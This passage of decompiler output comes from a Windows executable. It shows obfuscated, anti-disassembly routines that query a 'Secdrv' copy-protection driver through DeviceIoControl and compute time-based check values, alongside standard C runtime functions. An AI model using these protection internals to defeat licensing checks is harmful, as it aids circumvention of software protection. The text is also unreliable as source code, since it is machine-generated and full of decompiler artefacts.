      bVar8 = false;
      while (!bVar8) {
LAB_0040e9a4_1:
        bVar8 = true;
      }
      bVar8 = CARRY4((uint)local_1010,(uint)local_1018);
      local_1010 = local_1010 + (int)local_1018;
      uVar10 = !bVar8 || bVar8;
      if (bVar8 && !bVar8) {
        pcVar2 = (code *)swi(0x20);
        (*pcVar2)();
      }
      if ((bool)uVar10) goto LAB_0040ea42_1;
      bVar8 = false;
      while (!bVar8) {
LAB_0040ea42_1:
        bVar8 = true;
      }
      if (bVar8) goto LAB_0040ea6a_1;
      bVar8 = false;
      while (!bVar8) {
LAB_0040ea6a_1:
        bVar8 = true;
      }
    }
    pcVar4 = in_stack_00000008 + (int)local_1020;
    in_stack_00000010 = in_stack_00000010 + (int)local_1020;
    pcVar6 = in_stack_0000000c + -(int)local_1020;
    in_stack_00000008 = pcVar4;
    in_stack_0000000c = pcVar6;
  }
  if (in_stack_00000014 != (char *)0x0) {
    *(char **)in_stack_00000014 = DAT_0042cf38;
    pcVar4 = pcVar3;
    pcVar6 = in_stack_00000014;
  }
  return CONCAT44(pcVar6,CONCAT22((short)((uint)pcVar4 >> 0x10),1));
}



// WARNING: Instruction at (ram,0x0040edf6) overlaps instruction at (ram,0x0040edf5)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0040ee50)
// WARNING: Removing unreachable block (ram,0x0040eee2)
// WARNING: Removing unreachable block (ram,0x0040eed4)
// WARNING: Removing unreachable block (ram,0x0040eda9)
// WARNING: Removing unreachable block (ram,0x0040ed37)
// WARNING: Removing unreachable block (ram,0x0040ed0f)
// WARNING: Removing unreachable block (ram,0x0040ec83)
// WARNING: Removing unreachable block (ram,0x0040ec05)
// WARNING: Removing unreachable block (ram,0x0040ebdd)
// WARNING: Removing unreachable block (ram,0x0040eb51)
// WARNING: Removing unreachable block (ram,0x0040eb29)
// WARNING: Removing unreachable block (ram,0x0040eb1b)
// WARNING: Removing unreachable block (ram,0x0040eb43)
// WARNING: Removing unreachable block (ram,0x0040ebcf)
// WARNING: Removing unreachable block (ram,0x0040ebf7)
// WARNING: Removing unreachable block (ram,0x0040ec69)
// WARNING: Removing unreachable block (ram,0x0040ec91)
// WARNING: Removing unreachable block (ram,0x0040ec99)
// WARNING: Removing unreachable block (ram,0x0040ed1d)
// WARNING: Removing unreachable block (ram,0x0040ed9b)
// WARNING: Removing unreachable block (ram,0x0040edf8)
// WARNING: Removing unreachable block (ram,0x0040eeba)
// WARNING: Removing unreachable block (ram,0x0040ed45)
// WARNING: Removing unreachable block (ram,0x0040ed6c)
// WARNING: Removing unreachable block (ram,0x0040ec5b)
// WARNING: Removing unreachable block (ram,0x0040edea)
// WARNING: Removing unreachable block (ram,0x0040ee1f)
// WARNING: Removing unreachable block (ram,0x0040ed91)
// WARNING: Removing unreachable block (ram,0x0040eb78)
// WARNING: Removing unreachable block (ram,0x0040ec2c)
// WARNING: Removing unreachable block (ram,0x0040ed94)
// WARNING: Removing unreachable block (ram,0x0040ef09)
// WARNING: Removing unreachable block (ram,0x0040ec54)
// WARNING: Removing unreachable block (ram,0x0040eba0)
// WARNING: Removing unreachable block (ram,0x0040eb9d)
// WARNING: Removing unreachable block (ram,0x0040ec51)
// WARNING: Removing unreachable block (ram,0x0040eda0)
// WARNING: Removing unreachable block (ram,0x0040ec60)
// WARNING: Removing unreachable block (ram,0x0040ebd4)
// WARNING: Removing unreachable block (ram,0x0040eda6)
// WARNING: Removing unreachable block (ram,0x0040ebda)
// WARNING: Removing unreachable block (ram,0x0040ec66)
// WARNING: Removing unreachable block (ram,0x0040ec8e)
// WARNING: Removing unreachable block (ram,0x0040ec02)
// WARNING: Removing unreachable block (ram,0x0040ecb8)
// WARNING: Removing unreachable block (ram,0x0040ecdd)
// WARNING: Removing unreachable block (ram,0x0040ece0)
// WARNING: Removing unreachable block (ram,0x0040ed14)
// WARNING: Removing unreachable block (ram,0x0040ed1a)
// WARNING: Removing unreachable block (ram,0x0040ed42)

uint * __fastcall FUN_0040eae8(uint param_1,undefined4 param_2,byte *param_3,ushort param_4)

{
  code *pcVar1;
  uint *puVar2;
  undefined1 in_CF;
  bool bVar3;
  bool bVar4;
  int local_8;
  
  local_8 = -0x2c8654f;
  if (!(bool)in_CF) {
    in_CF = true;
  }
  if (!(bool)in_CF) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if ((bool)in_CF) goto LAB_0040eb20_1;
  bVar3 = false;
  while (!bVar3) {
LAB_0040eb20_1:
    bVar3 = true;
  }
  if (bVar3) goto LAB_0040eb48_1;
  bVar3 = false;
  while (!bVar3) {
LAB_0040eb48_1:
    bVar3 = true;
  }
  while (bVar3 = false, param_4 != 0) {
    bVar3 = CARRY4(DAT_0042cf38,(uint)*param_3 * local_8);
    DAT_0042cf38 = DAT_0042cf38 + (uint)*param_3 * local_8;
    if (bVar3) goto LAB_0040edef_1;
    bVar3 = false;
    while (!bVar3) {
LAB_0040edef_1:
      bVar3 = true;
    }
    param_3 = param_3 + 1;
    param_4 = param_4 - 1;
    local_8 = local_8 * -0x588acc6c + 0x3bc62bb2 + (uint)param_4;
  }
  while (bVar4 = false, bVar3) {
    bVar3 = (char)bRam00000000 < '\0';
    bRam00000000 = bRam00000000 << 1 | bVar3;
  }
  while (!bVar4) {
    bVar4 = true;
  }
  if (!bVar4) {
    puVar2 = (uint *)&DAT_90870972;
    bVar3 = false;
    while (!bVar3) {
LAB_0040eed9_1:
      bVar3 = true;
    }
    if (!bVar3) {
      puVar2 = (uint *)&DAT_90870972;
    }
    return puVar2;
  }
  puVar2 = (uint *)0x0;
  goto LAB_0040eed9_1;
}



// WARNING: Removing unreachable block (ram,0x0040ef58)

int __cdecl FUN_0040ef20(int *param_1)

{
  ushort uVar2;
  int iVar1;
  
  uVar2 = (ushort)((uint)param_1 >> 0x10);
  if (*param_1 == 0) {
    iVar1 = (uint)uVar2 << 0x10;
  }
  else if ((*param_1 == 1) && ((uint)param_1[1] < 2)) {
    iVar1 = (uint)uVar2 << 0x10;
  }
  else {
    iVar1 = CONCAT22(uVar2,1);
  }
  return iVar1;
}



bool FUN_0040ef63(void)

{
  HANDLE hObject;
  
  hObject = FUN_0040ef8c();
  if (hObject != (HANDLE)0xffffffff) {
    CloseHandle(hObject);
  }
  return hObject != (HANDLE)0xffffffff;
}



HANDLE FUN_0040ef8c(void)

{
  HANDLE pvVar1;
  CHAR local_108 [260];
  
  wsprintfA(local_108,s______s_0042967c,s_Secdrv_00429674);
  pvVar1 = CreateFileA(local_108,0xc0000000,3,(LPSECURITY_ATTRIBUTES)0x0,3,0x80,(HANDLE)0x0);
  return pvVar1;
}



bool FUN_0040efd8(void)

{
  BOOL BVar1;
  bool bVar2;
  DWORD local_c;
  HANDLE local_8;
  
  local_8 = FUN_0040ef8c();
  if (local_8 == (HANDLE)0xffffffff) {
    bVar2 = false;
  }
  else {
    BVar1 = DeviceIoControl(local_8,0xef002407,DAT_0042d5f8,0x514,
                            (LPVOID)((int)DAT_0042d5f8 + 0x514),0x610,&local_c,(LPOVERLAPPED)0x0);
    bVar2 = BVar1 != 0;
    if (local_8 != (HANDLE)0x0) {
      CloseHandle(local_8);
    }
  }
  return bVar2;
}



undefined4 FUN_0040f04c(void)

{
  undefined4 *in_EAX;
  
  if (DAT_0042d5f8 == (undefined4 *)0x0) {
    DAT_0042d5f8 = (undefined4 *)FUN_0040f650(0xb24);
    if (DAT_0042d5f8 == (undefined4 *)0x0) {
      return 0;
    }
    _memset(DAT_0042d5f8,0,0xb24);
    *DAT_0042d5f8 = 1;
    DAT_0042d5f8[1] = 2;
    in_EAX = DAT_0042d5f8;
    DAT_0042d5f8[2] = 0;
  }
  return CONCAT22((short)((uint)in_EAX >> 0x10),1);
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined8 __fastcall FUN_0040f0b8(undefined4 param_1,undefined4 param_2)

{
  return CONCAT44(param_2,_DAT_7ffe0000);
}



undefined4 __fastcall
FUN_0040f0d5(undefined4 param_1,undefined4 param_2,uint *param_3,uint *param_4)

{
  uint uVar1;
  uint *puVar2;
  undefined8 uVar3;
  undefined4 local_10;
  int local_c;
  undefined4 local_8;
  
  local_8 = 0xf367ac7f;
  uVar3 = FUN_0040f0b8(param_1,param_2);
  FUN_0040f280((byte)&local_8,(int)((ulonglong)uVar3 >> 0x20),&local_8,&local_10);
  *param_3 = (uint)uVar3;
  puVar2 = param_3;
  for (local_c = 3; local_c != 0; local_c = local_c + -1) {
    uVar1 = FUN_0040f2f9((byte)&local_10,puVar2);
    param_3[local_c] = uVar1;
    puVar2 = (uint *)(*param_3 ^ param_3[local_c]);
    *param_3 = (uint)puVar2;
  }
  *param_4 = (uint)uVar3;
  return CONCAT22((short)((ulonglong)uVar3 >> 0x10),1);
}



int __cdecl FUN_0040f152(uint *param_1,int *param_2)

{
  ushort uVar2;
  int iVar1;
  uint uVar3;
  undefined8 uVar4;
  
  uVar3 = *param_1 ^ param_1[1] ^ param_1[2];
  uVar4 = FUN_0040f0b8(uVar3 ^ param_1[3],uVar3);
  uVar3 = (int)uVar4 - *param_2;
  uVar2 = (ushort)(uVar3 >> 0x10);
  if (uVar3 < 0xb) {
    iVar1 = CONCAT22(uVar2,1);
  }
  else {
    iVar1 = (uint)uVar2 << 0x10;
  }
  return iVar1;
}



undefined4 __cdecl FUN_0040f1aa(undefined4 param_1,undefined4 *param_2,uint param_3,uint *param_4)

{
  int iVar1;
  undefined4 *puVar2;
  
  iVar1 = DAT_0042d5f8;
  *(undefined4 *)(DAT_0042d5f8 + 0xc) = param_1;
  FUN_0040f0d5(iVar1 + 0x10,param_1,(uint *)(iVar1 + 0x10),param_4);
  *(uint *)(iVar1 + 0x410) = param_3;
  puVar2 = FUN_00411410((undefined4 *)(iVar1 + 0x414),param_2,param_3);
  return CONCAT22((short)((uint)puVar2 >> 0x10),1);
}



undefined4 __cdecl FUN_0040f1ff(undefined4 *param_1,uint param_2,int *param_3)

{
  int iVar1;
  uint uVar2;
  undefined4 uVar3;
  
  iVar1 = DAT_0042d5f8;
  uVar2 = FUN_0040ef20((int *)(DAT_0042d5f8 + 0x514));
  if ((uVar2 & 0xffff) == 0) {
    uVar3 = 0x6f;
  }
  else {
    uVar2 = FUN_0040f152((uint *)(iVar1 + 0x520),param_3);
    if ((uVar2 & 0xffff) == 0) {
      uVar3 = 0x70;
    }
    else {
      FUN_00411410(param_1,(undefined4 *)(iVar1 + 0x924),param_2);
      uVar3 = 0x6e;
    }
  }
  return uVar3;
}



// WARNING: Instruction at (ram,0x0040f2e9) overlaps instruction at (ram,0x0040f2e8)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0040f2eb)
// WARNING: Removing unreachable block (ram,0x0040f2b9)
// WARNING: Removing unreachable block (ram,0x0040f2dd)
// WARNING: Removing unreachable block (ram,0x0040f2ab)

undefined4 * __fastcall
FUN_0040f280(byte param_1,undefined4 param_2,undefined4 *param_3,undefined4 *param_4)

{
  code *pcVar1;
  undefined1 in_CF;
  bool bVar2;
  
  if (!(bool)in_CF) {
    in_CF = true;
  }
  if (!(bool)in_CF) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if ((bool)in_CF) goto LAB_0040f2b0_1;
  bVar2 = false;
  while (!bVar2) {
LAB_0040f2b0_1:
    bVar2 = true;
  }
  *param_4 = *param_3;
  if (bVar2) goto LAB_0040f2e2_1;
  bVar2 = false;
  while (!bVar2) {
LAB_0040f2e2_1:
    bVar2 = true;
  }
  if (!bVar2) {
    param_4 = (undefined4 *)&DAT_90870972;
  }
  return param_4;
}



// WARNING: Instruction at (ram,0x0040f44a) overlaps instruction at (ram,0x0040f449)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0040f3e7)
// WARNING: Removing unreachable block (ram,0x0040f44c)
// WARNING: Removing unreachable block (ram,0x0040f424)
// WARNING: Removing unreachable block (ram,0x0040f40f)
// WARNING: Removing unreachable block (ram,0x0040f3aa)
// WARNING: Removing unreachable block (ram,0x0040f374)
// WARNING: Removing unreachable block (ram,0x0040f39c)
// WARNING: Removing unreachable block (ram,0x0040f40c)
// WARNING: Removing unreachable block (ram,0x0040f416)
// WARNING: Removing unreachable block (ram,0x0040f43e)
// WARNING: Removing unreachable block (ram,0x0040f382)
// WARNING: Removing unreachable block (ram,0x0040f41b)
// WARNING: Removing unreachable block (ram,0x0040f473)
// WARNING: Removing unreachable block (ram,0x0040f498)
// WARNING: Removing unreachable block (ram,0x0040f421)
// WARNING: Removing unreachable block (ram,0x0040f49b)
// WARNING: Removing unreachable block (ram,0x0040f449)

int __fastcall FUN_0040f2f9(byte param_1,undefined4 param_2)

{
  code *pcVar1;
  undefined1 in_CF;
  bool bVar2;
  int *in_stack_00000004;
  
  if (!(bool)in_CF) {
    in_CF = true;
  }
  if (!(bool)in_CF) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if (!(bool)in_CF) {
    in_CF = true;
  }
  if (!(bool)in_CF) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if ((bool)in_CF) goto LAB_0040f379_1;
  bVar2 = false;
  while (!bVar2) {
LAB_0040f379_1:
    bVar2 = true;
  }
  if (bVar2) goto LAB_0040f3a1_1;
  bVar2 = false;
  while (!bVar2) {
LAB_0040f3a1_1:
    bVar2 = true;
  }
  *in_stack_00000004 = *in_stack_00000004 * -0xd5acb1b + 0x361962e9;
  return *in_stack_00000004;
}



// Library Function - Single Match
//  _strncpy
// 
// Libraries: Visual Studio 1998 Debug, Visual Studio 1998 Release

char * __cdecl _strncpy(char *_Dest,char *_Source,size_t _Count)

{
  uint uVar1;
  uint uVar2;
  char cVar3;
  uint uVar4;
  uint *puVar5;
  
  if (_Count == 0) {
    return _Dest;
  }
  puVar5 = (uint *)_Dest;
  if (((uint)_Source & 3) != 0) {
    while( true ) {
      uVar4 = *(uint *)_Source;
      _Source = (char *)((int)_Source + 1);
      *(char *)puVar5 = (char)uVar4;
      puVar5 = (uint *)((int)puVar5 + 1);
      _Count = _Count - 1;
      if (_Count == 0) {
        return _Dest;
      }
      if ((char)uVar4 == '\0') break;
      if (((uint)_Source & 3) == 0) {
        uVar4 = _Count >> 2;
        goto joined_r0x0040f51e;
      }
    }
    do {
      if (((uint)puVar5 & 3) == 0) {
        uVar4 = _Count >> 2;
        cVar3 = '\0';
        if (uVar4 == 0) goto LAB_0040f55b;
        goto LAB_0040f5c9;
      }
      *(char *)puVar5 = '\0';
      puVar5 = (uint *)((int)puVar5 + 1);
      _Count = _Count - 1;
    } while (_Count != 0);
    return _Dest;
  }
  uVar4 = _Count >> 2;
  if (uVar4 != 0) {
    do {
      uVar1 = *(uint *)_Source;
      uVar2 = *(uint *)_Source;
      _Source = (char *)((int)_Source + 4);
      if (((uVar1 ^ 0xffffffff ^ uVar1 + 0x7efefeff) & 0x81010100) != 0) {
        if ((char)uVar2 == '\0') {
          *puVar5 = 0;
joined_r0x0040f5c5:
          while( true ) {
            uVar4 = uVar4 - 1;
            puVar5 = puVar5 + 1;
            if (uVar4 == 0) break;
LAB_0040f5c9:
            *puVar5 = 0;
          }
          cVar3 = '\0';
          _Count = _Count & 3;
          if (_Count != 0) goto LAB_0040f55b;
          return _Dest;
        }
        if ((char)(uVar2 >> 8) == '\0') {
          *puVar5 = uVar2 & 0xff;
          goto joined_r0x0040f5c5;
        }
        if ((uVar2 & 0xff0000) == 0) {
          *puVar5 = uVar2 & 0xffff;
          goto joined_r0x0040f5c5;
        }
        if ((uVar2 & 0xff000000) == 0) {
          *puVar5 = uVar2;
          goto joined_r0x0040f5c5;
        }
      }
      *puVar5 = uVar2;
      puVar5 = puVar5 + 1;
      uVar4 = uVar4 - 1;
joined_r0x0040f51e:
    } while (uVar4 != 0);
    _Count = _Count & 3;
    if (_Count == 0) {
      return _Dest;
    }
  }
  do {
    cVar3 = (char)*(uint *)_Source;
    _Source = (char *)((int)_Source + 1);
    *(char *)puVar5 = cVar3;
    puVar5 = (uint *)((int)puVar5 + 1);
    if (cVar3 == '\0') {
      while (_Count = _Count - 1, _Count != 0) {
LAB_0040f55b:
        *(char *)puVar5 = cVar3;
        puVar5 = (uint *)((int)puVar5 + 1);
      }
      return _Dest;
    }
    _Count = _Count - 1;
  } while (_Count != 0);
  return _Dest;
}



void __cdecl FUN_0040f5e0(undefined *param_1)

{
  undefined *lpMem;
  byte *pbVar1;
  int local_4;
  
  lpMem = param_1;
  if (param_1 != (undefined *)0x0) {
    FUN_004119f0(9);
    pbVar1 = (byte *)FUN_00411e10(lpMem,&local_4,(uint *)&param_1);
    if (pbVar1 != (byte *)0x0) {
      FUN_00411e70(local_4,(int)param_1,pbVar1);
      FUN_00411a70(9);
      return;
    }
    FUN_00411a70(9);
    HeapFree(DAT_0042fe8c,0,lpMem);
  }
  return;
}



void __cdecl FUN_0040f650(uint param_1)

{
  FUN_0040f670(param_1,DAT_0042d6fc);
  return;
}



int * __cdecl FUN_0040f670(uint param_1,int param_2)

{
  int *piVar1;
  int iVar2;
  
  if (param_1 < 0xffffffe1) {
    if (param_1 == 0) {
      param_1 = 1;
    }
    do {
      if (param_1 < 0xffffffe1) {
        piVar1 = FUN_0040f6c0(param_1);
      }
      else {
        piVar1 = (int *)0x0;
      }
      if (piVar1 != (int *)0x0) {
        return piVar1;
      }
      if (param_2 == 0) {
        return (int *)0x0;
      }
      iVar2 = FUN_00412360(param_1);
    } while (iVar2 != 0);
  }
  return (int *)0x0;
}



int * __cdecl FUN_0040f6c0(int param_1)

{
  int *piVar1;
  uint dwBytes;
  
  dwBytes = param_1 + 0xfU & 0xfffffff0;
  if (dwBytes <= DAT_0042b9bc) {
    FUN_004119f0(9);
    piVar1 = FUN_00411ed0(param_1 + 0xfU >> 4);
    FUN_00411a70(9);
    if (piVar1 != (int *)0x0) {
      return piVar1;
    }
  }
  piVar1 = HeapAlloc(DAT_0042fe8c,0,dwBytes);
  return piVar1;
}



int __cdecl FUN_0040f720(byte *param_1)

{
  byte bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  byte *pbVar6;
  
  while( true ) {
    if (DAT_0042989c < 2) {
      uVar2 = (byte)PTR_DAT_00429690[(uint)*param_1 * 2] & 8;
    }
    else {
      uVar2 = FUN_00410560((uint)*param_1,8);
    }
    if (uVar2 == 0) break;
    param_1 = param_1 + 1;
  }
  uVar2 = (uint)*param_1;
  pbVar6 = param_1 + 1;
  if ((uVar2 == 0x2d) || (uVar4 = uVar2, uVar2 == 0x2b)) {
    uVar4 = (uint)*pbVar6;
    pbVar6 = param_1 + 2;
  }
  iVar5 = 0;
  while( true ) {
    if (DAT_0042989c < 2) {
      uVar3 = (byte)PTR_DAT_00429690[uVar4 * 2] & 4;
    }
    else {
      uVar3 = FUN_00410560(uVar4,4);
    }
    if (uVar3 == 0) break;
    bVar1 = *pbVar6;
    pbVar6 = pbVar6 + 1;
    iVar5 = (uVar4 - 0x30) + iVar5 * 10;
    uVar4 = (uint)bVar1;
  }
  if (uVar2 == 0x2d) {
    iVar5 = -iVar5;
  }
  return iVar5;
}



// Library Function - Single Match
//  _strncmp
// 
// Libraries: Visual Studio 1998 Debug, Visual Studio 1998 Release

int __cdecl _strncmp(char *_Str1,char *_Str2,size_t _MaxCount)

{
  char cVar1;
  char cVar2;
  size_t sVar3;
  int iVar4;
  uint uVar5;
  char *pcVar6;
  char *pcVar7;
  
  uVar5 = 0;
  sVar3 = _MaxCount;
  pcVar6 = _Str1;
  if (_MaxCount != 0) {
    do {
      if (sVar3 == 0) break;
      sVar3 = sVar3 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    iVar4 = _MaxCount - sVar3;
    do {
      pcVar6 = _Str2;
      pcVar7 = _Str1;
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      pcVar7 = _Str1 + 1;
      pcVar6 = _Str2 + 1;
      cVar2 = *_Str1;
      cVar1 = *_Str2;
      _Str2 = pcVar6;
      _Str1 = pcVar7;
    } while (cVar1 == cVar2);
    uVar5 = 0;
    if ((byte)pcVar6[-1] <= (byte)pcVar7[-1]) {
      if (pcVar6[-1] == pcVar7[-1]) {
        return 0;
      }
      uVar5 = 0xfffffffe;
    }
    uVar5 = ~uVar5;
  }
  return uVar5;
}



int __cdecl FUN_0040f810(undefined1 *param_1,char *param_2)

{
  int iVar1;
  undefined1 *local_20;
  int local_1c;
  undefined1 *local_18;
  undefined4 local_14;
  
  local_18 = param_1;
  local_20 = param_1;
  local_14 = 0x42;
  local_1c = 0x7fffffff;
  iVar1 = FUN_004124f0((int *)&local_20,param_2,(undefined4 *)&stack0x0000000c);
  local_1c = local_1c + -1;
  if (-1 < local_1c) {
    *local_20 = 0;
    return iVar1;
  }
  FUN_004123c0(0,(int *)&local_20);
  return iVar1;
}



// Library Function - Single Match
//  _strrchr
// 
// Libraries: Visual Studio 1998 Debug, Visual Studio 1998 Release

char * __cdecl _strrchr(char *_Str,int _Ch)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  char *pcVar4;
  
  iVar2 = -1;
  do {
    pcVar4 = _Str;
    if (iVar2 == 0) break;
    iVar2 = iVar2 + -1;
    pcVar4 = _Str + 1;
    cVar1 = *_Str;
    _Str = pcVar4;
  } while (cVar1 != '\0');
  iVar2 = -(iVar2 + 1);
  pcVar4 = pcVar4 + -1;
  do {
    pcVar3 = pcVar4;
    if (iVar2 == 0) break;
    iVar2 = iVar2 + -1;
    pcVar3 = pcVar4 + -1;
    cVar1 = *pcVar4;
    pcVar4 = pcVar3;
  } while ((char)_Ch != cVar1);
  pcVar3 = pcVar3 + 1;
  if (*pcVar3 != (char)_Ch) {
    pcVar3 = (char *)0x0;
  }
  return pcVar3;
}



// Library Function - Single Match
//  _strchr
// 
// Libraries: Visual Studio 1998 Debug, Visual Studio 1998 Release

char * __cdecl _strchr(char *_Str,int _Val)

{
  uint uVar1;
  char cVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  
  while (((uint)_Str & 3) != 0) {
    uVar1 = *(uint *)_Str;
    if ((char)uVar1 == (char)_Val) {
      return (char *)(uint *)_Str;
    }
    _Str = (char *)((int)_Str + 1);
    if ((char)uVar1 == '\0') {
      return (char *)0x0;
    }
  }
  while( true ) {
    while( true ) {
      uVar1 = *(uint *)_Str;
      uVar4 = uVar1 ^ CONCAT22(CONCAT11((char)_Val,(char)_Val),CONCAT11((char)_Val,(char)_Val));
      uVar3 = uVar1 ^ 0xffffffff ^ uVar1 + 0x7efefeff;
      puVar5 = (uint *)((int)_Str + 4);
      if (((uVar4 ^ 0xffffffff ^ uVar4 + 0x7efefeff) & 0x81010100) != 0) break;
      _Str = (char *)puVar5;
      if ((uVar3 & 0x81010100) != 0) {
        if ((uVar3 & 0x1010100) != 0) {
          return (char *)0x0;
        }
        if ((uVar1 + 0x7efefeff & 0x80000000) == 0) {
          return (char *)0x0;
        }
      }
    }
    uVar1 = *(uint *)_Str;
    if ((char)uVar1 == (char)_Val) {
      return (char *)(uint *)_Str;
    }
    if ((char)uVar1 == '\0') {
      return (char *)0x0;
    }
    cVar2 = (char)(uVar1 >> 8);
    if (cVar2 == (char)_Val) {
      return (char *)((int)_Str + 1);
    }
    if (cVar2 == '\0') {
      return (char *)0x0;
    }
    cVar2 = (char)(uVar1 >> 0x10);
    if (cVar2 == (char)_Val) {
      return (char *)((int)_Str + 2);
    }
    if (cVar2 == '\0') break;
    cVar2 = (char)(uVar1 >> 0x18);
    if (cVar2 == (char)_Val) {
      return (char *)((int)_Str + 3);
    }
    _Str = (char *)puVar5;
    if (cVar2 == '\0') {
      return (char *)0x0;
    }
  }
  return (char *)0x0;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void __cdecl FUN_0040fe10(int *param_1)

{
  DWORD DVar1;
  int iVar2;
  _SYSTEMTIME local_cc;
  _SYSTEMTIME local_bc;
  _TIME_ZONE_INFORMATION local_ac;
  
  GetLocalTime(&local_bc);
  GetSystemTime(&local_cc);
  if (local_cc.wMinute == DAT_0042d622) {
    if (local_cc.wHour == DAT_0042d620) {
      if (local_cc.wDay == DAT_0042d61e) {
        if (local_cc.wMonth == DAT_0042d61a) {
          if (local_cc.wYear == DAT_0042d618) goto LAB_0040fedf;
        }
      }
    }
  }
  DVar1 = GetTimeZoneInformation(&local_ac);
  if (DVar1 == 0xffffffff) {
    DAT_0042d610 = -1;
  }
  else if (((DVar1 == 2) && (local_ac.DaylightDate.wMonth != 0)) && (local_ac.DaylightBias != 0)) {
    DAT_0042d610 = 1;
  }
  else {
    DAT_0042d610 = 0;
  }
  DAT_0042d618 = local_cc.wYear;
  DAT_0042d61a = local_cc.wMonth;
  _DAT_0042d61c = local_cc.wDayOfWeek;
  DAT_0042d61e = local_cc.wDay;
  DAT_0042d620 = local_cc.wHour;
  DAT_0042d622 = local_cc.wMinute;
  _DAT_0042d624 = local_cc.wSecond;
  DAT_0042d624_2 = local_cc.wMilliseconds;
LAB_0040fedf:
  iVar2 = FUN_00413ab0((uint)local_bc.wYear,(uint)local_bc.wMonth,(uint)local_bc.wDay,
                       (uint)local_bc.wHour,(uint)local_bc.wMinute,(uint)local_bc.wSecond,
                       DAT_0042d610);
  if (param_1 != (int *)0x0) {
    *param_1 = iVar2;
  }
  return;
}



// WARNING: Unable to track spacebase fully for stack

void FUN_0040ff40(void)

{
  uint in_EAX;
  undefined1 *puVar1;
  undefined4 unaff_retaddr;
  
  puVar1 = &stack0x00000004;
  for (; 0xfff < in_EAX; in_EAX = in_EAX - 0x1000) {
    puVar1 = puVar1 + -0x1000;
  }
  *(undefined4 *)(puVar1 + (-4 - in_EAX)) = unaff_retaddr;
  return;
}



undefined1 * __cdecl FUN_004101e0(int *param_1)

{
  int iVar1;
  int iVar2;
  DWORD *pDVar3;
  DWORD DVar4;
  char *pcVar5;
  char *pcVar6;
  char *pcVar7;
  int iVar8;
  int iVar9;
  
  pDVar3 = FUN_00413de0();
  if (pDVar3[0xe] == 0) {
    DVar4 = FUN_0040f650(0x1a);
    pDVar3[0xe] = DVar4;
    pcVar5 = &DAT_0042d628;
    if (DVar4 == 0) goto LAB_0041020b;
  }
  pcVar5 = (char *)pDVar3[0xe];
LAB_0041020b:
  iVar1 = param_1[6];
  iVar2 = param_1[4];
  pcVar7 = pcVar5;
  iVar8 = 0;
  do {
    pcVar6 = pcVar7;
    iVar9 = iVar8 + 1;
    *pcVar6 = "SunMonTueWedThuFriSat"[iVar1 * 3 + iVar8];
    pcVar6[4] = "JanFebMarAprMayJunJulAugSepOctNovDec"[iVar2 * 3 + iVar8];
    pcVar7 = pcVar6 + 1;
    iVar8 = iVar9;
  } while (iVar9 < 3);
  pcVar6[1] = ' ';
  pcVar6[5] = ' ';
  pcVar7 = FUN_004102d0(pcVar6 + 6,param_1[3]);
  *pcVar7 = ' ';
  pcVar7 = FUN_004102d0(pcVar7 + 1,param_1[2]);
  *pcVar7 = ':';
  pcVar7 = FUN_004102d0(pcVar7 + 1,param_1[1]);
  *pcVar7 = ':';
  pcVar7 = FUN_004102d0(pcVar7 + 1,*param_1);
  *pcVar7 = ' ';
  pcVar7 = FUN_004102d0(pcVar7 + 1,param_1[5] / 100 + 0x13);
  pcVar7 = FUN_004102d0(pcVar7,param_1[5] % 100);
  *pcVar7 = '\n';
  pcVar7[1] = '\0';
  return pcVar5;
}



char * __cdecl FUN_004102d0(char *param_1,int param_2)

{
  *param_1 = (((char)(param_2 / 10) + (char)(param_2 >> 0x1f)) -
             (char)((longlong)param_2 * 0x66666667 >> 0x3f)) + '0';
  param_1[1] = (char)(param_2 % 10) + '0';
  return param_1 + 2;
}



tm * __cdecl FUN_00410310(int *param_1)

{
  int *piVar1;
  tm *ptVar2;
  int iVar3;
  int iVar4;
  
  piVar1 = param_1;
  if (*param_1 < 0) {
    return (tm *)0x0;
  }
  FUN_00413e60();
  iVar3 = *piVar1;
  if ((iVar3 < 0x3f481) || (0x7ffc0b7e < iVar3)) {
    ptVar2 = (tm *)FUN_004145c0(piVar1);
    iVar4 = __isindst(ptVar2);
    iVar3 = ptVar2->tm_sec;
    if (iVar4 != 0) {
      iVar3 = iVar3 - DAT_0042bf18;
    }
    param_1 = (int *)(iVar3 - DAT_0042bf10);
    iVar3 = (int)param_1 % 0x3c;
    ptVar2->tm_sec = iVar3;
    if (iVar3 < 0) {
      ptVar2->tm_sec = iVar3 + 0x3c;
      param_1 = param_1 + -0xf;
    }
    param_1 = (int *)((int)param_1 / 0x3c + ptVar2->tm_min);
    iVar3 = (int)param_1 % 0x3c;
    ptVar2->tm_min = iVar3;
    if (iVar3 < 0) {
      ptVar2->tm_min = iVar3 + 0x3c;
      param_1 = param_1 + -0xf;
    }
    param_1 = (int *)((int)param_1 / 0x3c + ptVar2->tm_hour);
    iVar3 = (int)param_1 % 0x18;
    ptVar2->tm_hour = iVar3;
    if (iVar3 < 0) {
      ptVar2->tm_hour = iVar3 + 0x18;
      param_1 = param_1 + -6;
    }
    iVar3 = (int)param_1 / 0x18;
    if (0 < iVar3) {
      ptVar2->tm_wday = (iVar3 + ptVar2->tm_wday) % 7;
      ptVar2->tm_mday = ptVar2->tm_mday + iVar3;
      ptVar2->tm_yday = ptVar2->tm_yday + iVar3;
      return ptVar2;
    }
    if (iVar3 < 0) {
      ptVar2->tm_wday = (iVar3 + 7 + ptVar2->tm_wday) % 7;
      iVar4 = ptVar2->tm_mday + iVar3;
      ptVar2->tm_mday = iVar4;
      if (iVar4 < 1) {
        ptVar2->tm_yday = 0x16c;
